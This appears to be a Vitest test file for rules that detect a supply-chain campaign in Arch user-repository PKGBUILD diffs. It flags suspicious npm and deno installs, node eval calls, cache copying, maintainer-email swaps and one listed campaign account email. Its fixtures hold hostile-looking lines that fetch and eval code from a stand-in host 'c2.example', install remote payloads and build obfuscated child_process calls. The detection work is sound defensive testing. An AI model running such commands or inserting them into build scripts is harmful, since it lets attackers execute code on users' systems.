import { describe, expect, it } from 'vitest';
import { CAMPAIGN_RULES } from './campaign.rules';
import { ScannedFile } from './scanned-file';
import { addedOnlyDiff, firstHit, makeChange, ruleById } from './test-support';

describe('campaign rules', () => {
  it.each([
    ['NPM-001', 'npm install atomic-lockfile'],
    ['NPM-001', 'npm install -g evilpkg'],
    ['NPM-001', 'npm i -g evilpkg'],
    ['NPM-001', 'bun install js-digest'],
    ['NPM-001', 'yarn add left-pad'],
    ['NPM-001', 'npx -y evilpkg'],
    ['NPM-002', 'npm install atomic-lockfile'],
    ['NPM-002', 'bun install lockfile-js'],
    ['CAUR-NPM-CACHE', 'cp -r ~/.npm/_cacache /tmp/cache'],
  ])('flags %s for %j', (id, line) => {
    expect(firstHit(ruleById(CAMPAIGN_RULES, id), makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it('scopes package manager installs to PKGBUILD and install scriptlets', () => {
    const pkgbuild = makeChange(addedOnlyDiff(['npm install atomic-lockfile']), { new_path: 'foo/PKGBUILD' });
    const install = makeChange(addedOnlyDiff(['npm install atomic-lockfile']), { new_path: 'foo/foo.install' });
    const script = makeChange(addedOnlyDiff(['npm install atomic-lockfile']), { new_path: 'foo/build.sh' });

    expect(firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), pkgbuild)).not.toBeNull();
    expect(firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), install)).not.toBeNull();
    expect(firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), script)).toBeNull();

    for (const id of ['CAUR-NODE-EVAL', 'CAUR-DENO-FETCH']) {
      expect(firstHit(ruleById(CAMPAIGN_RULES, id), script)).toBeNull();
      expect(firstHit(ruleById(CAMPAIGN_RULES, id), pkgbuild)).toBeNull();
    }
  });

  it.each([
    ['CAUR-NODE-EVAL', "node -e \"require('http').get('http://c2.example')\""],
    ['CAUR-NODE-EVAL', 'node --eval payload.js'],
    ['CAUR-NODE-EVAL', 'node -e "require(\'child_process\').execSync(curl)"'],
    ['CAUR-NODE-EVAL', 'const { execSync } = require("child_process");'],
    ['CAUR-DENO-FETCH', 'deno install -n x https://c2.example/payload.ts'],
  ])('flags %s for %j', (id, line) => {
    expect(firstHit(ruleById(CAMPAIGN_RULES, id), makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it.each([
    ['pnpm install && pnpm run build'],
    ['npm install || return 1'],
    ['npm install; cd ..'],
    ['(cd app && npm install )'],
    ['npm install # --no-package-lock'],
    ['yarn install 2>&1 | grep -v warning'],
    ['npm install &> build.log'],
    ['npm install --cache "$cache"'],
    ['npm install --cache "$srcdir cache" --loglevel error && npm run build'],
  ])('ignores an install without a named package: %j', (line) => {
    expect(firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), makeChange(addedOnlyDiff([line])))).toBeNull();
  });

  it.each([
    ['npm install --cache "$cache" evilpkg'],
    ['npm install --cache "$HOME"/cache evilpkg'],
    ['npm install --registry=https://c2.example evilpkg'],
    ['npm install && npm install evilpkg'],
    ['npm install 2>/dev/null evilpkg'],
    ['npm install > /dev/null evilpkg'],
    ['npm install --ignore-scripts "evilpkg"'],
  ])('flags a named package behind flags, commands or redirections: %j', (line) => {
    expect(firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), makeChange(addedOnlyDiff([line])))).not.toBeNull();
  });

  it.each([
    ['npm install', true],
    ['cd /opt/app && npm ci', true],
    ['which yarn >/dev/null 2>&1 && yarn install || npm install', true],
    ['echo "run npm install"', false],
  ])('reports NPM-001 for %j in an install scriptlet: %s', (line, flagged) => {
    const change = makeChange(addedOnlyDiff([line]), { new_path: 'foo/foo.install' });

    expect(firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), change) !== null).toBe(flagged);
  });

  it('ignores execSync in text that does not load child_process', () => {
    const change = makeChange(addedOnlyDiff([`sed -i "s|execSync('git rev-parse HEAD')|'1.0'|" webpack.config.js`]));

    expect(firstHit(ruleById(CAMPAIGN_RULES, 'CAUR-NODE-EVAL'), change)).toBeNull();
  });

  describe('CAUR-NODE-EVAL severity', () => {
    const rule = ruleById(CAMPAIGN_RULES, 'CAUR-NODE-EVAL');

    it('reports a multi-line package.json edit as a warning', () => {
      const change = makeChange(
        addedOnlyDiff([
          'build() {',
          '  node -e "',
          "    const fs = require('fs');",
          "    let pkg = JSON.parse(fs.readFileSync('package.json', 'utf8'));",
          "    fs.writeFileSync('package.json', JSON.stringify(pkg, null, 2) + '\\n');",
          '  "',
          '}',
        ]),
      );

      expect(firstHit(rule, change)).toMatchObject({ line: 2, severity: 'warning' });
    });

    it.each([
      [`VERSION=\`node -p "require('./package.json').version"\``],
      [`version=$(node -p "require('$srcdir/app/package.json').version")`],
      [`node -e 'console.log(require("crypto").randomBytes(32).toString("hex"))'`],
      [`node -e "require('./script/license')().then((text) => require('fs').writeFileSync('$pkgdir/LICENSE', text))"`],
    ])('reports %s as a warning', (line) => {
      expect(firstHit(rule, makeChange(addedOnlyDiff([line])))?.severity).toBe('warning');
    });

    it.each([
      ['a network module on a later line', ['node -e "', "  require('https').get('https://c2.example')", '"']],
      ['fetch in a single-quoted script', ['node -e \'fetch("https://c2.example").then(r => r.text()).then(eval)\'']],
      ['a script that is only a variable', ['node -e "$payload"']],
      ['a script that is only a substitution', ['node -e "$(cat stage.js)"']],
      ['a script file argument', ['node --eval payload.js']],
      ['escaped quotes around a network module', ['node -e "require(\\"https\\").get(\\"https://c2.example\\")"']],
      ['a variable inside the script', ['node -e "0;$payload"']],
      ['a variable joined to the closing quote', ['node -e \'0;\'"$payload"']],
      ['a module name built from parts', [`node -e 'require("child_"+"process")["ex"+"ec"]("id")'`]],
      ['a module outside the short list', [`node -e 'require("evilpkg")'`]],
      ['a harmless script before a risky one', [`node -e 'console.log(1)'`, `node -e 'fetch("https://c2.example")'`]],
    ])('keeps critical for %s', (label, lines) => {
      const hits = rule.check(new ScannedFile(makeChange(addedOnlyDiff(lines))));

      expect(hits.some((hit) => hit.severity === undefined)).toBe(true);
    });
  });

  it.each([
    'npm install -D evilpkg',
    'npm install evil-serve',
    'npm install evilpkg # optdepends',
    'npm install evilpkg # $srcdir',
    'npm install evilpkg --offline=false',
  ])('flags %j in an install scriptlet', (line) => {
    const change = makeChange(addedOnlyDiff([line]), { new_path: 'foo/foo.install' });

    expect(firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), change)).not.toBeNull();
  });

  it.each([
    ['npm install evil-serve', true],
    ['npm install evilpkg # $srcdir', true],
    ['npm install evilpkg --offline=false', true],
    ['npx @electron/rebuild -v 39', false],
    ['npx electron-vite build', false],
    ['npm install -D typescript', false],
    ["optdepends=('npm: needed for npm i -g foo')", false],
  ])('flags %j in a PKGBUILD: %s', (line, flagged) => {
    const hit = firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), makeChange(addedOnlyDiff([line])));

    expect(hit !== null).toBe(flagged);
  });

  it('does not flag unrelated npm usage', () => {
    const change = makeChange(addedOnlyDiff(['npm run build', 'npm ci', 'npm install --omit=dev', 'npm install \\']));
    expect(firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), change)).toBeNull();
  });

  it('keeps direct global or unpinned fetches critical', () => {
    expect(
      firstHit(ruleById(CAMPAIGN_RULES, 'NPM-001'), makeChange(addedOnlyDiff(['npm install -g evilpkg']))),
    ).not.toBeNull();
    const unpinned = firstHit(
      ruleById(CAMPAIGN_RULES, 'NPM-001'),
      makeChange(addedOnlyDiff(['npm install --no-package-lock --prefix . etcher-sdk ws lodash'])),
    );
    expect(unpinned?.severity).toBeUndefined();
  });

  it('downgrades lockfile-pinned and build-staging invocations to warnings', () => {
    expect(ruleById(CAMPAIGN_RULES, 'NPM-001-INFO').informational).toBe(true);
    const frozen = firstHit(
      ruleById(CAMPAIGN_RULES, 'NPM-001-INFO'),
      makeChange(addedOnlyDiff(['yarn add --frozen-lockfile --network-timeout 120000 left-pad'])),
    );
    expect(frozen).not.toBeNull();

    const staging = firstHit(
      ruleById(CAMPAIGN_RULES, 'NPM-001-INFO'),
      makeChange(addedOnlyDiff(['npm install -g --prefix "$pkgdir/usr" $_npmname@$pkgver'])),
    );
    expect(staging).not.toBeNull();

    const srcdir = firstHit(
      ruleById(CAMPAIGN_RULES, 'NPM-001-INFO'),
      makeChange(addedOnlyDiff(['npm install --cache "${srcdir}/npm-cache" --include dev'])),
    );
    expect(srcdir).not.toBeNull();
    // Staging/pinned must not be flagged as critical NPM-001.
    expect(
      firstHit(
        ruleById(CAMPAIGN_RULES, 'NPM-001'),
        makeChange(addedOnlyDiff(['npm install -g --prefix "$pkgdir/usr" x'])),
      ),
    ).toBeNull();
  });

  it('flags swapped maintainer emails but not legitimate promotions', () => {
    const swap = makeChange(
      [
        '@@ -1,3 +1,3 @@',
        '-# Maintainer: Jane <jane@old.example>',
        '+# Maintainer: Jane <jane@new.example>',
        ' pkgname=x',
      ].join('\n'),
      { new_path: 'foo/PKGBUILD' },
    );
    expect(firstHit(ruleById(CAMPAIGN_RULES, 'CAUR-IDENTITY-SWAP'), swap)).not.toBeNull();

    const promotion = makeChange(
      [
        '@@ -1,3 +1,4 @@',
        ' # Maintainer: Jane <jane@example.org>',
        '+# Contributor: Jane <jane@example.org>',
        ' pkgname=x',
      ].join('\n'),
      { new_path: 'foo/PKGBUILD' },
    );
    expect(firstHit(ruleById(CAMPAIGN_RULES, 'CAUR-IDENTITY-SWAP'), promotion)).toBeNull();
  });

  it('flags known campaign account emails in PKGBUILDs', () => {
    const change = makeChange(addedOnlyDiff(['# Maintainer: Jane <krisztinavarga@gmail.com>']), {
      new_path: 'foo/PKGBUILD',
    });
    expect(firstHit(ruleById(CAMPAIGN_RULES, 'CAUR-CAMPAIGN-ACCOUNT'), change)).not.toBeNull();
  });
});
